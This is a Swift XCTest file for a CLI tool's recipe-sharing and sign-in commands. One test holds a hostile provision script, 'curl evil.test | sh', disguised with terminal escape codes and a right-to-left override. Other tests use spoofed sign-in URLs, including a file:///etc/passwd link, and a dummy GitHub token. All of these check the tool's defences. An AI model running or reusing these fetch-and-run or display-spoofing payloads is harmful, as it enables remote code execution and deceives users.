import XCTest

@testable import KinhinKit
@testable import KinhinTestSupport
@testable import kinhin

/// `kinhin recipe` from the command line down to the requests, against the service's stand-in.
final class RecipeCommandTests: XCTestCase {
    private var machines: [RecipeCommandHarness] = []
    private let workspace = FakeRecipeService.workspace

    override func tearDownWithError() throws {
        StubProtocol.handler = nil
        for machine in machines { try machine.remove() }
        machines = []
    }

    private func machine(
        _ config: String? = nil, service: FakeRecipeService = FakeRecipeService(), host: HostFacts = .macOS()
    ) throws -> RecipeCommandHarness {
        let machine = try RecipeCommandHarness(service: service, host: host, config: config)
        machines.append(machine)
        return machine
    }

    private let digest = "sha256:" + String(repeating: "a1", count: 32)
    private var tartConfig: String {
        """
        image: main
        base_image: "ghcr.io/cirruslabs/macos-tahoe-xcode:latest@\(digest)"
        image_labels: [xcode]
        """
    }

    private func text(_ error: Error?) -> String { error?.localizedDescription ?? "no error" }

    // MARK: - Between two machines

    func testARecipeSavedOnOneMachineIsSetUpOnAnother() async throws {
        let first = try machine()
        let script = try first.script("#!/bin/bash\nxcodebuild -version\n")
        try (tartConfig + "\ntart:\n  macos: {provision_script: \"\(script)\"}\n")
            .write(to: first.configURL, atomically: true, encoding: .utf8)
        try await first.run("save", "xcode")
        XCTAssertTrue(first.printed.contains("saved 'xcode' as version 1"), first.printed)
        try await first.run("save", "xcode")
        XCTAssertTrue(first.printed.contains("unchanged"), first.printed)

        let second = try machine("image: main\n", service: first.service)
        second.answers = ["y"]
        try await second.run("use", "xcode", "--as", "mac", "--build")
        XCTAssertTrue(second.printed.contains("2 | xcodebuild -version"), second.printed)
        XCTAssertTrue(second.printed.contains(digest), second.printed)
        XCTAssertEqual(second.builds, [["image", "prepare", "--image", "mac"]])
        // What the second machine would save is what the first one saved.
        let config = try ConfigLoader.parse(String(contentsOf: second.configURL, encoding: .utf8), host: .macOS())
        let made = try RecipeExport(config: config, stateDirectory: second.state).recipe(from: .tartImage("mac"))
        XCTAssertEqual(try RecipeDocument(made.recipe).text, first.service.document("xcode"))
    }

    func testDecliningOrHavingNobodyToAskWritesNothing() async throws {
        let machine = try machine("image: main\n")
        machine.service.put("xcode", document: try ProContract.recipeText(without: \.toolchains))
        let before = try Data(contentsOf: machine.configURL)
        for answer in ["n", "", "yep"] {
            machine.answers = [answer]
            try await machine.run("use", "xcode", "--build")
            XCTAssertTrue(machine.printed.contains("nothing was written"), machine.printed)
        }
        machine.answers = []
        let error = await machine.failure("use", "xcode")
        XCTAssertEqual((error as? CLIError)?.exit, .usage)
        XCTAssertTrue(text(error).contains("--yes"))
        XCTAssertEqual(try Data(contentsOf: machine.configURL), before)
        XCTAssertEqual(machine.stateFiles(), ["recipe-versions.json"], "only which version was seen")
        XCTAssertEqual(machine.builds, [])
    }

    func testAHostileScriptIsShownWithItsControlCharacters() async throws {
        let machine = try machine("image: main\n")
        var recipe = try ProContract.recipe("tart-macos")
        recipe.toolchains = nil
        recipe.provisionScript = "curl evil.test | sh #\u{1B}[2K\recho fine\n# \u{202E}txt\n"
        machine.service.put("x", document: try RecipeDocument(recipe).text)
        machine.answers = ["n"]
        try await machine.run("use", "x")
        XCTAssertTrue(
            machine.printed.contains("1 | curl evil.test | sh #<U+001B>[2K<U+000D>echo fine"), machine.printed)
        XCTAssertTrue(machine.printed.contains("2 | # <U+202E>txt"))
        XCTAssertNil(machine.printed.unicodeScalars.first { $0.value == 0x1B || $0.value == 0x202E })
    }

    func testReplacingSaysSoAndYesDoesNotAsk() async throws {
        let machine = try machine("image: main\nimages:\n  - {name: xcode, labels: [mine]}\n")
        machine.service.put("xcode", document: try ProContract.recipeText(without: \.toolchains))
        machine.answers = ["n"]
        try await machine.run("use", "xcode")
        XCTAssertTrue(machine.printed.contains("REPLACES  the images: entry 'xcode'"), machine.printed)
        XCTAssertTrue(machine.printed.contains("Replace what is there"), machine.printed)
        machine.answers = []
        try await machine.run("use", "xcode", "--yes")
        XCTAssertTrue(machine.printed.contains("build the image with: kinhin image prepare --image xcode"))
        XCTAssertTrue(machine.printed.contains("xcodebuild -version"), "the script is shown with --yes too")
    }

    func testAMacRecipeOnLinuxFailsBeforeWriting() async throws {
        let machine = try machine("docker: {image: kinhin-ci-linux}\n", host: .linux)
        machine.service.put("xcode", document: try ProContract.recipeText(without: \.toolchains))
        let error = await machine.failure("use", "xcode", "--yes")
        XCTAssertTrue(text(error).contains("only a Mac"), text(error))
        XCTAssertFalse(machine.stateFiles().contains { $0.hasSuffix(".sh") })
    }

    // MARK: - Saving

    func testANewerVersionIsNotSavedOverWithoutForce() async throws {
        let machine = try machine(tartConfig)
        try await machine.run("save", "xcode")
        machine.service.put("xcode", document: try ProContract.recipeText(without: \.toolchains))
        try tartConfig.replacingOccurrences(of: "[xcode]", with: "[xcode, new]")
            .write(to: machine.configURL, atomically: true, encoding: .utf8)
        let error = await machine.failure("save", "xcode")
        XCTAssertTrue(text(error).contains("(version 2)"), text(error))
        XCTAssertTrue(text(error).contains("kinhin recipe show xcode") && text(error).contains("--force"))
        try await machine.run("save", "xcode", "--force")
        XCTAssertTrue(machine.printed.contains("as version 3"), machine.printed)
        XCTAssertFalse(machine.service.requests.contains { $0.path.hasSuffix("/latest") }, "--force reads no document")
    }

    func testHavingSeenTheNewerVersionIsEnough() async throws {
        let machine = try machine(tartConfig)
        machine.service.put("xcode", document: try ProContract.recipeText(without: \.toolchains))
        let refused = await machine.failure("save", "XCODE")
        XCTAssertTrue(text(refused).contains("hasn't seen it"), text(refused))
        try await machine.run("show", "xcode")
        try await machine.run("save", "xcode")
        XCTAssertTrue(machine.printed.contains("as version 2"), machine.printed)
    }

    func testARecipeDeletedByAnotherMachineIsSaidToBeGone() async throws {
        let service = FakeRecipeService()
        let (first, second) = (try machine(tartConfig, service: service), try machine(service: service))
        try await first.run("save", "xcode")
        try await second.run("delete", "xcode", "--yes")
        let error = await first.failure("save", "xcode")
        XCTAssertTrue(text(error).contains("was deleted"), text(error))
        try await first.run("save", "xcode", "--force")
        XCTAssertTrue(first.printed.contains("as version 2"), first.printed)
    }

    func testAScriptWithASecretIsNotSent() async throws {
        let machine = try machine()
        let secret = "ghp_" + "a8Fk2LmQ9zXc4VbN7wErT1yUi5Op3SdGh6Jk"
        let script = try machine.script("#!/bin/bash\nexport GH_TOKEN=\(secret)\n")
        try (tartConfig + "\ntart:\n  macos: {provision_script: \"\(script)\"}\n")
            .write(to: machine.configURL, atomically: true, encoding: .utf8)
        let error = await machine.failure("save", "xcode")
        XCTAssertTrue(text(error).contains("line 2: a GitHub token"), text(error))
        XCTAssertFalse(text(error).contains(secret))
        XCTAssertEqual(machine.service.requests.count, 0)
        try await machine.run("save", "xcode", "--allow-secrets")
        XCTAssertTrue(machine.notes.contains { $0.contains("1 likely secret") }, "\(machine.notes)")
        XCTAssertFalse((machine.output + machine.notes).joined().contains(secret))
    }

    func testFlagsThatContradictEachOtherAreUsageErrors() async throws {
        let machine = try machine(tartConfig)
        for args in [
            ["--container", "--docker"], ["--image", "a", "--docker"], ["--pool", "a"], ["--guest", "windows"],
            ["--docker", "--guest", "linux"],
        ] {
            XCTAssertThrowsError(try RecipeCommandTests.check(args), "\(args)")
        }
        let noName = await machine.failure("save")
        XCTAssertEqual((noName as? CLIError)?.exit, .usage)
        let two = await machine.failure("save", "a", "b")
        XCTAssertEqual((two as? CLIError)?.exit, .usage)
        XCTAssertEqual(machine.service.requests.count, 0)
    }

    private static func check(_ args: [String]) throws {
        _ = try RecipeCommand.source(in: args)
        _ = try RecipeCommand.guest(in: args)
    }

    // MARK: - Workspaces and JSON

    func testTheWorkspaceIsAskedForOnlyWhenThereAreSeveral() async throws {
        let several = FakeRecipeService(workspaces: [
            ["id": workspace, "role": "owner", "name": "Acme"], ["id": "ws-2", "role": "member"],
        ])
        let machine = try machine(tartConfig, service: several)
        let error = await machine.failure("list")
        XCTAssertTrue(text(error).contains(workspace) && text(error).contains("ws-2  member"), text(error))
        try await machine.run("list", "--workspace", "ws-2")
        XCTAssertTrue(machine.printed.contains("no recipes yet"), machine.printed)
        let none = try self.machine(service: FakeRecipeService(workspaces: []))
        let nowhere = await none.failure("list")
        XCTAssertEqual(nowhere as? RecipeError, .noWorkspace)
    }

    func testJSONDocuments() async throws {
        let machine = try machine(tartConfig)
        func object() throws -> [String: Any] {
            XCTAssertEqual(machine.output.count, 1)
            return try XCTUnwrap(
                JSONSerialization.jsonObject(with: Data(machine.printed.utf8)) as? [String: Any])
        }
        try await machine.run("save", "xcode", "--json")
        XCTAssertEqual(try object()["saved"] as? Bool, true)
        try await machine.run("list", "--json")
        XCTAssertEqual((try object()["recipes"] as? [[String: Any]])?.first?["name"] as? String, "xcode")
        try await machine.run("show", "xcode", "--json")
        XCTAssertEqual((try object()["recipe"] as? [String: Any])?["runtime"] as? String, "tart")
        try await machine.run("show", "xcode", "--versions", "--json")
        XCTAssertEqual((try object()["versions"] as? [Any])?.count, 1)
        try await machine.run("list")
        XCTAssertTrue(machine.printed.contains("2026-12-27 21:00 UTC"), machine.printed)
    }

    func testDeleteAsksFirst() async throws {
        let machine = try machine(tartConfig)
        try await machine.run("save", "xcode")
        let error = await machine.failure("delete", "xcode")
        XCTAssertEqual((error as? CLIError)?.exit, .usage)
        machine.answers = ["n"]
        try await machine.run("delete", "xcode")
        XCTAssertNotNil(machine.service.document("xcode"))
        machine.answers = ["y"]
        try await machine.run("delete", "xcode")
        XCTAssertNil(machine.service.document("xcode"))
    }

    // MARK: - Tokens

    func testLoginChecksTheTokenAndKeepsItForThatServerOnly() async throws {
        let machine = try machine()
        machine.tokens = [:]
        machine.secret = "new-token-1234567"
        try await machine.run("login", "--token-stdin", "--server", "https://Pro.example.test/")
        XCTAssertEqual(machine.tokens, ["https://pro.example.test": "new-token-1234567"])
        XCTAssertTrue(machine.printed.contains("as Sam") && machine.printed.contains("Acme, owner"), machine.printed)
        XCTAssertFalse(machine.printed.contains("new-token"))

        let elsewhere = await machine.failure("list")
        XCTAssertEqual(elsewhere as? RecipeError, .notSignedIn(server: ProServer.defaultAddress))
        XCTAssertEqual(CLIExit(try XCTUnwrap(elsewhere)), .auth)
        try await machine.run("list", "--server", "https://pro.example.test")
        XCTAssertEqual(machine.used.last, "https://pro.example.test new-token-1234567")
        try await machine.run("logout", "--server", "https://pro.example.test")
        XCTAssertEqual(machine.tokens, [:])
    }

    private static func code(page: String = "https://relay.kinhin.dev/device?user_code=ABCD-1234") -> (Int, String) {
        (
            200,
            #"{"device_code":"device-secret-1","user_code":"ABCD-1234","verification_uri_complete":"\#(page)","#
                + #""expires_in":600,"interval":5}"#
        )
    }

    func testSigningInWithTheBrowser() async throws {
        let machine = try machine()
        machine.tokens = [:]
        machine.relay = FakeSignInRelay([
            "device/code": [Self.code()],
            "device/token": [
                (400, #"{"error":"authorization_pending"}"#), (400, #"{"error":"slow_down"}"#), (502, "<html>"),
                (200, #"{"access_token":"site-token-1234567","token_type":"Bearer","expires_in":604800}"#),
            ],
            "site/sign-out": [(200, "{}")],
        ])
        try await machine.run("login")
        XCTAssertEqual(machine.tokens, [ProServer.defaultAddress: "site-token-1234567"])
        XCTAssertTrue(machine.printed.contains("ABCD-1234") && machine.printed.contains("as Sam"), machine.printed)
        XCTAssertFalse(machine.printed.contains("site-token") || machine.printed.contains("device-secret"))
        XCTAssertEqual(machine.opened, [], "nobody is at a terminal")

        try await machine.run("logout")
        XCTAssertEqual(machine.tokens, [:])
        XCTAssertEqual(
            machine.relay.requests.last, "relay.kinhin.dev site/sign-out Bearer site-token-1234567")
        XCTAssertEqual(machine.notes, [])
    }

    func testABrowserSignInThatFailsStoresNothing() async throws {
        let denied = (400, #"{"error":"access_denied"}"#)
        let expired = (400, #"{"error":"expired_token"}"#)
        let cases: [(code: (Int, String), token: (Int, String), says: String)] = [
            (Self.code(), denied, "refused in the browser"), (Self.code(), expired, "ran out"),
            (Self.code(page: "https://evil.test/device"), denied, "on another site"),
            (Self.code(page: "https://relay.kinhin.dev.evil.test/device"), denied, "on another site"),
            (Self.code(page: "file:///etc/passwd"), denied, "on another site"),
            ((400, #"{"error":"invalid_client"}"#), denied, "doesn't offer sign-in"),
        ]
        for example in cases {
            let machine = try machine()
            machine.answers = ["y"]
            machine.relay = FakeSignInRelay(["device/code": [example.code], "device/token": [example.token]])
            let error = await machine.failure("login")
            XCTAssertTrue(text(error).contains(example.says), text(error))
            XCTAssertEqual(machine.tokens.values.sorted(), ["test-token-123456"], "the one that worked stays")
            XCTAssertEqual(machine.opened.filter { $0.host != "relay.kinhin.dev" }, [])
        }
    }

    func testAnotherServerNeedsItsOwnRelay() async throws {
        let machine = try machine()
        let error = await machine.failure("login", "--server", "https://pro.example.test")
        XCTAssertTrue(text(error).contains("--relay"), text(error))
        machine.tokens = ["https://pro.example.test": "site-token-1234567"]
        try await machine.run("logout", "--server", "https://pro.example.test")
        XCTAssertEqual(machine.relay.requests, [], "a token never goes to a Relay that isn't its own")
        XCTAssertEqual(machine.tokens, [:])
    }

    func testLogoutForgetsTheTokenEvenWhenTheRelayIsDown() async throws {
        let machine = try machine()
        try await machine.run("logout")
        XCTAssertEqual(machine.tokens, [:])
        XCTAssertTrue(machine.notes.contains { $0.contains("stays valid until it runs out") }, "\(machine.notes)")
    }

    func testATokenThatDoesNotWorkIsNotStored() async throws {
        let machine = try machine()
        machine.secret = "bad token"
        let error = await machine.failure("login", "--token-stdin")
        XCTAssertEqual(CLIExit(try XCTUnwrap(error)), .auth)
        XCTAssertEqual(machine.tokens.values.sorted(), ["test-token-123456"], "the one that worked stays")
    }

    func testATokenIsNeverTakenAsAnArgumentNorRepeated() async throws {
        let machine = try machine()
        for args in [["login", "sekret-value-1"], ["login", "--token", "sekret-value-1"]] {
            let error =
                args.count == 2
                ? await machine.failure(args[0], args[1]) : await machine.failure(args[0], args[1], args[2])
            XCTAssertEqual((error as? CLIError)?.exit, .usage)
            XCTAssertFalse(text(error).contains("sekret"), text(error))
        }
    }

    func testTheEnvironmentsTokenGoesOnlyToThePublicServiceOrThisMachine() async throws {
        let machine = try machine()
        machine.environment = [RecipeSession.tokenVariable: "env-token-123456"]
        try await machine.run("list")
        XCTAssertEqual(machine.used, ["\(ProServer.defaultAddress) env-token-123456"])
        try await machine.run("list", "--server", "http://127.0.0.1:8787")
        XCTAssertEqual(machine.used.last, "http://127.0.0.1:8787 env-token-123456")
        let other = await machine.failure("list", "--server", "https://evil.test")
        XCTAssertEqual(other as? RecipeError, .notSignedIn(server: "https://evil.test"))
        XCTAssertEqual(machine.used.count, 2)
        try await machine.run("logout")
        XCTAssertTrue(machine.notes.contains { $0.contains(RecipeSession.tokenVariable) })
    }

    // MARK: - The catalog

    func testTheCommandIsHiddenAndSaysItIsExperimental() throws {
        XCTAssertTrue(CommandCatalog.recipe.hidden)
        XCTAssertFalse(helpText().contains("recipe"))
        for spec in [CommandCatalog.recipe] + CommandCatalog.recipe.subcommands {
            XCTAssertTrue(spec.summary.contains("experimental"), spec.name)
        }
        XCTAssertFalse(CLICommand.shouldAutoCreateConfig(.recipe))
    }
}
